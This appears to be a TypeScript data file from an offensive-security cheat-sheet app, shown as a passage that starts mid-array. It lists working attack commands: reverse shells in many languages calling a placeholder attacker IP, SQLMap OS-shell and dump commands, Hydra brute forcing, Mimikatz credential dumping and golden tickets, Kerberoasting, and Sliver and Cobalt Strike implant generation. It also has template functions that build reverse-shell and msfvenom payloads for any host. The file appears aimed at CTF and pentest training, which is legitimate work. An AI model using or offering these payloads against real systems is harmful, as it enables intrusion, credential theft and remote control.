      { id: "m10", label: "Meterpreter shell", command: "shell" },
      { id: "m11", label: "Sysinfo", command: "sysinfo" },
      { id: "m12", label: "Dump hashes", command: "run post/windows/gather/hashdump" },
    ],
  },
  {
    id: "shells",
    title: "Reverse Shells",
    icon: "terminal",
    color: "#00BFFF",
    items: [
      { id: "sh1", label: "Bash TCP", command: "bash -i >& /dev/tcp/<ip>/<port> 0>&1" },
      { id: "sh2", label: "Netcat listener", command: "nc -lvnp <port>" },
      { id: "sh3", label: "Netcat connect", command: "nc -e /bin/bash <ip> <port>" },
      { id: "sh4", label: "Python3", command: "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"<ip>\",<port>));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call([\"/bin/bash\"])'" },
      { id: "sh5", label: "PHP shell", command: "php -r '$sock=fsockopen(\"<ip>\",<port>);exec(\"/bin/sh -i <&3 >&3 2>&3\");'" },
      { id: "sh6", label: "Python pty upgrade", command: "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'" },
      { id: "sh7", label: "Fully interactive TTY", command: "stty raw -echo; fg" },
      { id: "sh8", label: "Socat listener", command: "socat TCP-LISTEN:<port>,reuseaddr FILE:`tty`,raw,echo=0" },
      { id: "sh9", label: "Perl shell", command: "perl -e 'use Socket;$i=\"<ip>\";$p=<port>;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'" },
      { id: "sh10", label: "Ruby shell", command: "ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"<ip>\",\"<port>\");while(cmd=c.gets);IO.popen(cmd,\"r\"){|io|c.print io.read}end'" },
    ],
  },
  {
    id: "sqlmap",
    title: "SQLMap",
    icon: "database",
    color: "#FFD700",
    items: [
      { id: "sq1", label: "Basic scan", command: "sqlmap -u 'http://target/?id=1'" },
      { id: "sq2", label: "List databases", command: "sqlmap -u 'http://target/?id=1' --dbs" },
      { id: "sq3", label: "List tables", command: "sqlmap -u 'http://target/?id=1' -D <db> --tables" },
      { id: "sq4", label: "Dump table", command: "sqlmap -u 'http://target/?id=1' -D <db> -T <table> --dump" },
      { id: "sq5", label: "POST request", command: "sqlmap -u 'http://target/login' --data='user=a&pass=b'" },
      { id: "sq6", label: "Cookie injection", command: "sqlmap -u 'http://target/' --cookie='PHPSESSID=abc'" },
      { id: "sq7", label: "OS shell", command: "sqlmap -u 'http://target/?id=1' --os-shell" },
      { id: "sq8", label: "Bypass WAF", command: "sqlmap -u 'http://target/?id=1' --tamper=space2comment" },
      { id: "sq9", label: "Risk/level", command: "sqlmap -u 'http://target/?id=1' --level=5 --risk=3" },
    ],
  },
  {
    id: "hydra",
    title: "Hydra",
    icon: "lock",
    color: "#FF6B6B",
    items: [
      { id: "h1", label: "SSH brute force", command: "hydra -l admin -P rockyou.txt ssh://<target>" },
      { id: "h2", label: "FTP brute force", command: "hydra -l admin -P rockyou.txt ftp://<target>" },
      { id: "h3", label: "HTTP form POST", command: "hydra -l admin -P rockyou.txt <target> http-post-form '/login:user=^USER^&pass=^PASS^:Invalid'" },
      { id: "h4", label: "Multiple users", command: "hydra -L users.txt -P passwords.txt ssh://<target>" },
      { id: "h5", label: "RDP brute force", command: "hydra -l admin -P rockyou.txt rdp://<target>" },
      { id: "h6", label: "MySQL brute force", command: "hydra -l root -P rockyou.txt <target> mysql" },
      { id: "h7", label: "Verbose mode", command: "hydra -l admin -P rockyou.txt -V ssh://<target>" },
      { id: "h8", label: "Resume attack", command: "hydra -R" },
    ],
  },
  {
    id: "privesc",
    title: "Privilege Escalation",
    icon: "arrow-up-circle",
    color: "#9B59B6",
    items: [
      { id: "p1", label: "Find SUID files", command: "find / -perm -u=s -type f 2>/dev/null" },
      { id: "p2", label: "Writable dirs", command: "find / -writable -type d 2>/dev/null" },
      { id: "p3", label: "Sudo permissions", command: "sudo -l" },
      { id: "p4", label: "Cron jobs", command: "cat /etc/crontab && ls /etc/cron*" },
      { id: "p5", label: "SUID bash escape", command: "bash -p" },
      { id: "p6", label: "Running processes", command: "ps aux | grep root" },
      { id: "p7", label: "Kernel version", command: "uname -a && cat /etc/os-release" },
      { id: "p8", label: "Network config", command: "ip a && route" },
      { id: "p9", label: "World writable", command: "find / -perm -o+w -type f 2>/dev/null | grep -v proc" },
      { id: "p10", label: "LinPEAS one-liner", command: "curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh" },
    ],
  },
  {
    id: "hashcrack",
    title: "Hash Cracking",
    icon: "key",
    color: "#20C997",
    items: [
      { id: "hc1", label: "John basic", command: "john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt" },
      { id: "hc2", label: "John show cracked", command: "john --show hashes.txt" },
      { id: "hc3", label: "Hashcat MD5", command: "hashcat -m 0 -a 0 hash.txt rockyou.txt" },
      { id: "hc4", label: "Hashcat SHA1", command: "hashcat -m 100 -a 0 hash.txt rockyou.txt" },
      { id: "hc5", label: "Hashcat NTLM", command: "hashcat -m 1000 -a 0 hash.txt rockyou.txt" },
      { id: "hc6", label: "Hashcat bcrypt", command: "hashcat -m 3200 -a 0 hash.txt rockyou.txt" },
      { id: "hc7", label: "Identify hash", command: "hashid <hash>" },
      { id: "hc8", label: "Crack /etc/shadow", command: "unshadow /etc/passwd /etc/shadow > combined.txt && john combined.txt" },
    ],
  },
  {
    id: "sliver",
    title: "Sliver C2",
    icon: "cpu",
    color: "#BF5FFF",
    items: [
      { id: "sv1", label: "Start server", command: "sliver-server" },
      { id: "sv2", label: "Generate mTLS implant (Linux)", command: "generate --mtls <C2-IP> --os linux --arch amd64 --save /tmp/implant" },
      { id: "sv3", label: "Generate mTLS implant (Windows)", command: "generate --mtls <C2-IP> --os windows --arch amd64 --save /tmp/implant.exe" },
      { id: "sv4", label: "Generate HTTP implant", command: "generate --http <C2-IP>:443 --os linux --save /tmp/implant" },
      { id: "sv5", label: "Start mTLS listener", command: "mtls --lport 443" },
      { id: "sv6", label: "Start HTTP listener", command: "http --lport 8443" },
      { id: "sv7", label: "Start DNS listener", command: "dns --domains c2.yourdomain.com" },
      { id: "sv8", label: "List sessions", command: "sessions" },
      { id: "sv9", label: "Interact with session", command: "use <SESSION-ID>" },
      { id: "sv10", label: "Shell on target", command: "shell" },
      { id: "sv11", label: "Execute command", command: "execute -o whoami" },
      { id: "sv12", label: "Upload file", command: "upload /local/file /remote/path" },
      { id: "sv13", label: "Download file", command: "download /remote/file /local/path" },
      { id: "sv14", label: "Inject into PID", command: "execute-shellcode --pid <PID> /path/to/shellcode.bin" },
      { id: "sv15", label: "Pivot via socks5", command: "socks5 start --port 1080" },
      { id: "sv16", label: "Generate shellcode", command: "generate --format shellcode --mtls <C2-IP> --save /tmp/shell.bin" },
    ],
  },
  {
    id: "cobalt_strike",
    title: "Cobalt Strike",
    icon: "crosshair",
    color: "#FF4500",
    items: [
      { id: "cs1", label: "Start TeamServer", command: "./TeamServer <IP> <password> /path/to/profile.c2" },
      { id: "cs2", label: "Connect GUI client", command: "./cobaltstrike  # then connect to TeamServer IP" },
      { id: "cs3", label: "List beacons", command: "# Cobalt Strike GUI → Cobalt Strike → Listeners" },
      { id: "cs4", label: "HTTP listener", command: "# Listeners → Add → HTTP → set Host/Port" },
      { id: "cs5", label: "HTTPS listener", command: "# Listeners → Add → HTTPS → set Host/Port/Cert" },
      { id: "cs6", label: "SMB listener (lateral)", command: "# Listeners → Add → SMB → pipe name" },
      { id: "cs7", label: "Generate Windows payload", command: "# Attacks → Packages → Windows Executable → select listener" },
      { id: "cs8", label: "Generate shellcode (raw)", command: "# Attacks → Packages → Raw Shellcode" },
      { id: "cs9", label: "Powershell stager", command: "# Attacks → Web Drive-by → Scripted Web Delivery → powershell" },
      { id: "cs10", label: "Aggressor script", command: "# Cobalt Strike → Script Manager → Load .cna" },
      { id: "cs11", label: "Beacon shell command", command: "shell whoami /all" },
      { id: "cs12", label: "Beacon hashdump", command: "hashdump" },
      { id: "cs13", label: "Beacon elevate to SYSTEM", command: "elevate svc-exe <listener>" },
      { id: "cs14", label: "Beacon lateral movement", command: "jump psexec <target> <listener>" },
      { id: "cs15", label: "SOCKS4a proxy", command: "socks 1080" },
      { id: "cs16", label: "Malleable C2 profile", command: "# Edit .c2profile → set URI, headers, sleep, jitter — load on TeamServer start" },
    ],
  },
  {
    id: "mimikatz",
    title: "Mimikatz",
    icon: "key",
    color: "#FFD700",
    items: [
      { id: "mk1", label: "Enable debug", command: "privilege::debug" },
      { id: "mk2", label: "Dump plaintext creds", command: "sekurlsa::logonpasswords" },
      { id: "mk3", label: "Dump NTLM hashes", command: "lsadump::sam" },
      { id: "mk4", label: "Dump DC secrets (DCSync)", command: "lsadump::dcsync /user:Administrator /domain:<domain>" },
      { id: "mk5", label: "Export Kerberos tickets", command: "sekurlsa::tickets /export" },
      { id: "mk6", label: "Pass-the-Hash", command: "sekurlsa::pth /user:<user> /domain:<domain> /ntlm:<hash> /run:cmd.exe" },
      { id: "mk7", label: "Golden ticket", command: "kerberos::golden /user:Administrator /domain:<domain> /sid:<SID> /krbtgt:<hash> /ptt" },
      { id: "mk8", label: "Silver ticket", command: "kerberos::golden /user:Administrator /domain:<domain> /sid:<SID> /target:<host> /service:cifs /rc4:<hash> /ptt" },
      { id: "mk9", label: "List tickets in memory", command: "kerberos::list" },
      { id: "mk10", label: "Purge tickets", command: "kerberos::purge" },
    ],
  },
  {
    id: "bloodhound",
    title: "BloodHound / AD",
    icon: "share-2",
    color: "#FF6B6B",
    items: [
      { id: "bh1", label: "Start neo4j", command: "neo4j start" },
      { id: "bh2", label: "Start BloodHound", command: "bloodhound" },
      { id: "bh3", label: "SharpHound collect all", command: "SharpHound.exe -c All" },
      { id: "bh4", label: "SharpHound stealth", command: "SharpHound.exe -c DCOnly --stealth" },
      { id: "bh5", label: "Python collector (from Kali)", command: "bloodhound-python -u <user> -p <pass> -d <domain> -ns <DC-IP> -c All" },
      { id: "bh6", label: "Find shortest path to DA", command: "# BloodHound GUI → Analysis → Shortest Paths to Domain Admins" },
      { id: "bh7", label: "Kerbrute user enum", command: "./kerbrute userenum --dc <DC-IP> -d <domain> users.txt" },
      { id: "bh8", label: "AS-REP Roasting", command: "python3 GetNPUsers.py <domain>/ -usersfile users.txt -format hashcat -dc-ip <DC-IP>" },
      { id: "bh9", label: "Kerberoasting", command: "python3 GetUserSPNs.py <domain>/<user>:<pass> -dc-ip <DC-IP> -request" },
      { id: "bh10", label: "Crack Kerberos ticket", command: "hashcat -m 13100 kerberoast.txt rockyou.txt" },
    ],
  },
];

// ─────────────────────────────────────────────
// CTF RESOURCES
// ─────────────────────────────────────────────

export const CTF_RESOURCES: CTFResource[] = [
  {
    id: "htb",
    name: "Hack The Box",
    description: "Real-world machines and challenges. Best platform for intermediate to advanced",
    url: "https://hackthebox.com",
    difficulty: "Intermediate–Advanced",
    color: "#9FEF00",
    icon: "box",
  },
  {
    id: "thm",
    name: "TryHackMe",
    description: "Guided learning paths perfect for beginners. Browser-based, no VPN needed",
    url: "https://tryhackme.com",
    difficulty: "Beginner–Intermediate",
    color: "#FF0066",
    icon: "flag",
  },
  {
    id: "picoctf",
    name: "PicoCTF",
    description: "Carnegie Mellon's free CTF for students. Great for learning fundamentals",
    url: "https://picoctf.org",
    difficulty: "Beginner",
    color: "#4A90E2",
    icon: "award",
  },
  {
    id: "ctftime",
    name: "CTFtime",
    description: "Global CTF calendar and scoreboard. Find upcoming competitions",
    url: "https://ctftime.org",
    difficulty: "All Levels",
    color: "#FFD700",
    icon: "clock",
  },
  {
    id: "overthewire",
    name: "OverTheWire",
    description: "Learn Linux and security through wargames — starts at absolute beginner",
    url: "https://overthewire.org/wargames",
    difficulty: "Beginner",
    color: "#00BFFF",
    icon: "terminal",
  },
  {
    id: "vulnhub",
    name: "VulnHub",
    description: "Download vulnerable VMs to practice offline — no internet required",
    url: "https://vulnhub.com",
    difficulty: "Intermediate",
    color: "#FF8C00",
    icon: "server",
  },
  {
    id: "exploit_db",
    name: "Exploit-DB",
    description: "Searchable archive of exploits, shellcode, and CVEs",
    url: "https://exploit-db.com",
    difficulty: "Reference",
    color: "#FF4500",
    icon: "database",
  },
  {
    id: "gtfobins",
    name: "GTFOBins",
    description: "Unix binaries for escaping restrictions, privesc, and reverse shells",
    url: "https://gtfobins.github.io",
    difficulty: "Reference",
    color: "#39FF14",
    icon: "shield",
  },
  {
    id: "lolbas",
    name: "LOLBAS",
    description: "Living Off The Land Binaries for Windows — bypass security controls",
    url: "https://lolbas-project.github.io",
    difficulty: "Reference",
    color: "#9B59B6",
    icon: "monitor",
  },
  {
    id: "revshells",
    name: "RevShells.com",
    description: "Online reverse shell generator with all languages and encodings",
    url: "https://revshells.com",
    difficulty: "Reference",
    color: "#FF6B6B",
    icon: "link",
  },
];

// ─────────────────────────────────────────────
// PAYLOAD TEMPLATES
// ─────────────────────────────────────────────

export const PAYLOAD_TEMPLATES: PayloadTemplate[] = [
  {
    id: "bash_tcp",
    name: "Bash TCP",
    description: "Classic bash reverse shell via TCP",
    language: "bash",
    color: "#39FF14",
    template: (ip, port) => `bash -i >& /dev/tcp/${ip}/${port} 0>&1`,
  },
  {
    id: "nc_mkfifo",
    name: "Netcat mkfifo",
    description: "Netcat shell using named pipe — works without -e flag",
    language: "bash",
    color: "#39FF14",
    template: (ip, port) => `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${port} >/tmp/f`,
  },
  {
    id: "python3",
    name: "Python 3",
    description: "Python 3 reverse shell one-liner",
    language: "python",
    color: "#FFD700",
    template: (ip, port) =>
      `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'`,
  },
  {
    id: "python2",
    name: "Python 2",
    description: "Python 2 reverse shell one-liner",
    language: "python",
    color: "#FFD700",
    template: (ip, port) =>
      `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`,
  },
  {
    id: "php",
    name: "PHP",
    description: "PHP reverse shell — great for webshells",
    language: "php",
    color: "#9B59B6",
    template: (ip, port) =>
      `php -r '$sock=fsockopen("${ip}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
  },
  {
    id: "perl",
    name: "Perl",
    description: "Perl reverse shell",
    language: "perl",
    color: "#00BFFF",
    template: (ip, port) =>
      `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
  },
  {
    id: "ruby",
    name: "Ruby",
    description: "Ruby reverse shell",
    language: "ruby",
    color: "#FF6B6B",
    template: (ip, port) =>
      `ruby -rsocket -e'f=TCPSocket.open("${ip}",${port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
  },
  {
    id: "nc_e",
    name: "Netcat (-e)",
    description: "Netcat with -e flag (traditional netcat)",
    language: "bash",
    color: "#39FF14",
    template: (ip, port) => `nc -e /bin/sh ${ip} ${port}`,
  },
  {
    id: "socat",
    name: "Socat",
    description: "Socat reverse shell with TTY",
    language: "bash",
    color: "#FF8C00",
    template: (ip, port) => `socat TCP:${ip}:${port} EXEC:/bin/bash,pty,stderr,setsid,sigint,sane`,
  },
  {
    id: "powershell",
    name: "PowerShell",
    description: "Windows PowerShell reverse shell",
    language: "powershell",
    color: "#4A90E2",
    template: (ip, port) =>
      `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("${ip}",${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`,
  },
  {
    id: "msfvenom_linux",
    name: "MSFVenom Linux",
    description: "Generate a Linux ELF reverse shell payload",
    language: "msfvenom",
    color: "#FF4500",
    template: (ip, port) =>
      `msfvenom -p linux/x64/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f elf -o shell.elf && chmod +x shell.elf`,
  },
  {
    id: "msfvenom_windows",
    name: "MSFVenom Windows",
    description: "Generate a Windows EXE reverse shell payload",
    language: "msfvenom",
    color: "#FF4500",
    template: (ip, port) =>
      `msfvenom -p windows/x64/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f exe -o shell.exe`,
  },
  {
    id: "msfvenom_php",
    name: "MSFVenom PHP",
    description: "Generate a PHP reverse shell payload",
    language: "msfvenom",
    color: "#9B59B6",
    template: (ip, port) =>
      `msfvenom -p php/reverse_php LHOST=${ip} LPORT=${port} -f raw -o shell.php`,
  },
  {
    id: "sliver_mtls",
    name: "Sliver mTLS",
    description: "Generate a Sliver mTLS implant for Linux inside sliver-server console",
    language: "sliver",
    color: "#BF5FFF",
    template: (ip, port) =>
      `generate --mtls ${ip}:${port} --os linux --arch amd64 --save /tmp/sliver_implant`,
  },
  {
    id: "sliver_http",
    name: "Sliver HTTP",
    description: "Generate a Sliver HTTP implant (stageless) for Windows",
    language: "sliver",
    color: "#BF5FFF",
    template: (ip, port) =>
      `generate --http ${ip}:${port} --os windows --arch amd64 --format exe --save /tmp/sliver_implant.exe`,
  },
  {
    id: "sliver_shellcode",
    name: "Sliver Shellcode",
    description: "Generate raw shellcode for injection via Sliver",
    language: "sliver",
    color: "#BF5FFF",
    template: (ip, port) =>
      `generate --mtls ${ip}:${port} --os windows --arch amd64 --format shellcode --save /tmp/sliver_shell.bin`,
  },
  {
    id: "villain_linux",
    name: "Villain (bash)",
    description: "Generate a Villain-managed bash reverse shell one-liner",
    language: "bash",
    color: "#9B59B6",
    template: (ip, port) =>
      `# In Villain console: generate os=linux lhost=${ip} lport=${port}\n# Then execute the generated one-liner on target`,
  },
  {
    id: "empire_stager",
    name: "Empire Stager",
    description: "PowerShell Empire HTTP stager command",
    language: "powershell",
    color: "#FF8C00",
    template: (ip, port) =>
      `# In Empire client:\n# uselistener http\n# set Host http://${ip}:${port}\n# execute\n# usestager windows/launcher_bat\n# set Listener http\n# execute`,
  },
];
